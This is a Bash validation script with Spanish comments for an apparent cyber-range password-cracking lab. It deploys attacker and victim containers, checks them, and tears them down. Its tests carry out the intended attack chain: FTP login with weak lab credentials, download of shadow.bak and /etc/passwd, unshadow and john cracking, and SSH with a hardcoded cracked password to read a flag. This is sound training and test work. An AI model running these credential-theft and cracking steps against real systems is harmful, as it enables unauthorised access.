#!/usr/bin/env bash

# =============================================================================
# validate.sh — Valida que el escenario funciona correctamente y luego destruye
# Debe ejecutarse DESPUÉS de deploy.sh
# =============================================================================

set -euo pipefail

# -----------------------------------------------------------------------------
# Configuración
# -----------------------------------------------------------------------------
TECTONIC_INI="./tectonic.local.ini"
SCENARIO="./scenarios/password_cracking.yml"
TEST_SCRIPT="./test/test-cruzado.sh"
LOG_FILE="tectonic_validate_$(date +%Y%m%d_%H%M%S).log"

VICTIM_IP="10.0.1.5"
ATTACKER_IP="10.0.1.4"
ATTACKER_CONTAINER=""  # se detecta en el paso 2

# Timeout en segundos para esperar que los servicios levanten
SERVICE_WAIT_TIMEOUT=120

# Colores
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

# Contadores de resultados
TESTS_PASSED=0
TESTS_FAILED=0
TESTS_TOTAL=0

# -----------------------------------------------------------------------------
# Helpers
# -----------------------------------------------------------------------------
log()     { echo -e "${BLUE}[$(date +%H:%M:%S)]${NC} $*" | tee -a "$LOG_FILE"; }
success() { echo -e "${GREEN}[$(date +%H:%M:%S)] ✅ $*${NC}" | tee -a "$LOG_FILE"; }
warn()    { echo -e "${YELLOW}[$(date +%H:%M:%S)] ⚠️  $*${NC}" | tee -a "$LOG_FILE"; }
error()   { echo -e "${RED}[$(date +%H:%M:%S)] ❌ $*${NC}" | tee -a "$LOG_FILE"; }
section() { echo -e "\n${CYAN}[$(date +%H:%M:%S)] ── $* ──${NC}" | tee -a "$LOG_FILE"; }

TECTONIC_BIN=""

tectonic_cmd() {
    log "Ejecutando: tectonic $*"
    "$TECTONIC_BIN" -c "$TECTONIC_INI" "$SCENARIO" "$@" 2>&1 | tee -a "$LOG_FILE"
}

# Ejecuta una prueba y registra el resultado
# Uso: run_test "Nombre de la prueba" <comando>
run_test() {
    local name="$1"
    shift
    TESTS_TOTAL=$((TESTS_TOTAL + 1))
    log "🧪 TEST $TESTS_TOTAL: $name"

    if "$@" >> "$LOG_FILE" 2>&1; then
        success "PASS — $name"
        TESTS_PASSED=$((TESTS_PASSED + 1))
        return 0
    else
        error "FAIL — $name"
        TESTS_FAILED=$((TESTS_FAILED + 1))
        return 1
    fi
}

# Espera a que un puerto esté disponible
wait_for_port() {
    local host="$1"
    local port="$2"
    local timeout="$3"
    local elapsed=0

    while ! nc -z "$host" "$port" 2>/dev/null; do
        if [ "$elapsed" -ge "$timeout" ]; then
            return 1
        fi
        sleep 5
        elapsed=$((elapsed + 5))
    done
    return 0
}

# Ejecutar comando dentro del contenedor atacante
exec_as_trainee() {
    if [ -z "$ATTACKER_CONTAINER" ]; then
        error "ATTACKER_CONTAINER no está definido aún"
        return 1
    fi
    docker exec "$ATTACKER_CONTAINER" bash -c "$*"
}

# -----------------------------------------------------------------------------
# Cleanup — destruye siempre al salir
# -----------------------------------------------------------------------------
cleanup() {
    local exit_code=$?
    echo "" | tee -a "$LOG_FILE"

    # Resumen de pruebas
    section "RESUMEN DE PRUEBAS"
    log "Total:   $TESTS_TOTAL"
    success "Pasaron: $TESTS_PASSED"
    if [ "$TESTS_FAILED" -gt 0 ]; then
        error "Fallaron: $TESTS_FAILED"
    else
        log "Fallaron: $TESTS_FAILED"
    fi

    if [ $exit_code -ne 0 ] && [ "$TESTS_FAILED" -eq 0 ]; then
        error "El script terminó con error inesperado (código $exit_code)"
    fi

    # Destruir siempre
    if [ -n "$TECTONIC_BIN" ]; then
        section "DESTRUYENDO INFRAESTRUCTURA"
        log "🧹 Ejecutando destroy..."
        tectonic_cmd destroy || warn "destroy falló o no había nada que limpiar"
        success "Infraestructura destruida"
    fi

    log "Log guardado en: $LOG_FILE"
}
trap cleanup EXIT

# -----------------------------------------------------------------------------
# PASO 1 — Activar entorno Tectonic
# -----------------------------------------------------------------------------
section "ENTORNO"
log "🐍 Activando entorno Tectonic (~/.tectonic)..."

TECTONIC_ACTIVATE="$HOME/.tectonic/bin/activate"

if [ ! -f "$TECTONIC_ACTIVATE" ]; then
    error "No se encontró ~/.tectonic/bin/activate"
    error "Ejecuta primero: ./deploy.sh"
    exit 1
fi

# shellcheck source=/dev/null
source "$TECTONIC_ACTIVATE"

if ! command -v tectonic &>/dev/null; then
    error "tectonic no está disponible. Ejecuta primero ./deploy.sh"
    exit 1
fi

TECTONIC_BIN="$(command -v tectonic)"
success "Tectonic listo: $TECTONIC_BIN"

# -----------------------------------------------------------------------------
# PASO 2 — Verificar que el escenario está desplegado
# -----------------------------------------------------------------------------
section "VERIFICACIÓN DE DESPLIEGUE"
log "Contenedores Docker activos:"
docker ps --format '{{.Names}}' | tee -a "$LOG_FILE"

# Buscar attacker y victim con grep parcial (el nombre real incluye el prefijo del lab)
ALL_RUNNING=true
for name in "attacker" "victim"; do
    if docker ps --format '{{.Names}}' | grep -qi "$name"; then
        success "Contenedor '$name' encontrado"
    else
        error "Contenedor '$name' NO encontrado"
        ALL_RUNNING=false
    fi
done

# Elastic es opcional — advertir pero no bloquear
if docker ps --format '{{.Names}}' | grep -qi "elastic"; then
    success "Contenedor 'elastic' encontrado"
    ELASTIC_RUNNING=true
else
    warn "Contenedor 'elastic' no encontrado — las pruebas de Kibana se omitirán"
    ELASTIC_RUNNING=false
fi

if [ "$ALL_RUNNING" = false ]; then
    error "Faltan contenedores esenciales (attacker/victim). ¿Ejecutaste ./deploy.sh antes?"
    exit 1
fi

# Detectar nombre real del contenedor atacante para exec_as_trainee
ATTACKER_CONTAINER="$(docker ps --format '{{.Names}}' | grep -i attacker | head -1)"
log "Contenedor atacante detectado: $ATTACKER_CONTAINER"

# -----------------------------------------------------------------------------
# PASO 3 — Esperar a que los servicios estén listos
# -----------------------------------------------------------------------------
section "ESPERA DE SERVICIOS"
log "Esperando que FTP (21) y SSH (22) estén disponibles en $VICTIM_IP..."

if wait_for_port "$VICTIM_IP" 21 "$SERVICE_WAIT_TIMEOUT"; then
    success "Puerto 21 (FTP) disponible"
else
    error "Puerto 21 (FTP) no disponible después de ${SERVICE_WAIT_TIMEOUT}s"
    exit 1
fi

if wait_for_port "$VICTIM_IP" 22 "$SERVICE_WAIT_TIMEOUT"; then
    success "Puerto 22 (SSH) disponible"
else
    error "Puerto 22 (SSH) no disponible después de ${SERVICE_WAIT_TIMEOUT}s"
    exit 1
fi

# -----------------------------------------------------------------------------
# PASO 4 — Pruebas de validación del escenario
# -----------------------------------------------------------------------------
section "PRUEBAS DE VALIDACIÓN"

# TEST 1 — Conectividad básica attacker → victim
run_test "Conectividad attacker → victim (ping)" \
    exec_as_trainee "ping -c 2 -W 3 $VICTIM_IP"

# TEST 2 — Puerto FTP abierto en victim
run_test "Puerto 21 FTP abierto en victim" \
    exec_as_trainee "nc -z -w 5 $VICTIM_IP 21"

# TEST 3 — Puerto SSH abierto en victim
run_test "Puerto 22 SSH abierto en victim" \
    exec_as_trainee "nc -z -w 5 $VICTIM_IP 22"

# TEST 4 — Herramientas de ataque disponibles en attacker
run_test "hydra instalado en attacker" \
    exec_as_trainee "which hydra"

run_test "john instalado en attacker" \
    exec_as_trainee "which john"

run_test "nmap instalado en attacker" \
    exec_as_trainee "which nmap"

# TEST 5 — Acceso FTP con credenciales débiles (usuario = contraseña)
# Usa el primer usuario FTP del ndjson: halagia:halagia
run_test "Login FTP con credenciales débiles (halagia:halagia)" \
    exec_as_trainee "echo 'quit' | ftp -n $VICTIM_IP <<EOF
quote USER halagia
quote PASS halagia
quit
EOF"

# TEST 6 — shadow.bak accesible via FTP
run_test "shadow.bak descargable via FTP" \
    exec_as_trainee "
        cd /tmp &&
        rm -f shadow.bak &&
        ftp -n $VICTIM_IP <<EOF
quote USER halagia
quote PASS halagia
get shadow.bak /tmp/shadow.bak
quit
EOF
        test -f /tmp/shadow.bak && test -s /tmp/shadow.bak
    "

# TEST 7 — /etc/passwd accesible via FTP (sin chroot)
run_test "/etc/passwd descargable via FTP (sin chroot)" \
    exec_as_trainee "
        cd /tmp &&
        rm -f passwd_victim &&
        ftp -n $VICTIM_IP <<EOF
quote USER halagia
quote PASS halagia
cd /etc
get passwd /tmp/passwd_victim
quit
EOF
        test -f /tmp/passwd_victim && test -s /tmp/passwd_victim
    "

# TEST 8 — unshadow produce archivo combinado
run_test "unshadow genera archivo combinado" \
    exec_as_trainee "
        test -f /tmp/passwd_victim && test -f /tmp/shadow.bak &&
        unshadow /tmp/passwd_victim /tmp/shadow.bak > /tmp/tocrack &&
        test -s /tmp/tocrack
    "

# TEST 9 — john puede crackear al menos un hash
run_test "john crackea credenciales con --single" \
    exec_as_trainee "
        test -f /tmp/tocrack &&
        john --single /tmp/tocrack &&
        john --show /tmp/tocrack | grep -q ':'
    "

# TEST 10 — SSH con credenciales crackeadas (usuario shell conocido)
# Prueba con mmentesa:mariamentesana! (usuario del README)
run_test "SSH exitoso con credenciales crackeadas (mmentesa)" \
    exec_as_trainee "
        sshpass -p 'mariamentesana!' ssh \
            -o StrictHostKeyChecking=no \
            -o UserKnownHostsFile=/dev/null \
            -o ConnectTimeout=10 \
            mmentesa@$VICTIM_IP 'whoami'
    "

# TEST 11 — flag.txt existe y es legible
run_test "flag.txt existe y es legible via SSH" \
    exec_as_trainee "
        sshpass -p 'mariamentesana!' ssh \
            -o StrictHostKeyChecking=no \
            -o UserKnownHostsFile=/dev/null \
            -o ConnectTimeout=10 \
            mmentesa@$VICTIM_IP 'test -f ~/flag.txt && cat ~/flag.txt' | grep -qE '.{10,}'
    "

# TEST 12 — test-cruzado.sh propio del proyecto
section "TEST CRUZADO DEL PROYECTO"
if [ -f "$TEST_SCRIPT" ]; then
    chmod +x "$TEST_SCRIPT"
    run_test "test-cruzado.sh" bash "$TEST_SCRIPT"
else
    warn "No se encontró $TEST_SCRIPT en: $TEST_SCRIPT"
    warn "Verifica que el archivo existe y el path es correcto"
fi

# -----------------------------------------------------------------------------
# Resultado final (el destroy lo hace el trap)
# -----------------------------------------------------------------------------
section "RESULTADO FINAL"

if [ "$TESTS_FAILED" -eq 0 ]; then
    success "🎉 Todas las pruebas pasaron ($TESTS_PASSED/$TESTS_TOTAL)"
else
    error "Algunas pruebas fallaron ($TESTS_FAILED/$TESTS_TOTAL)"
    exit 1
fi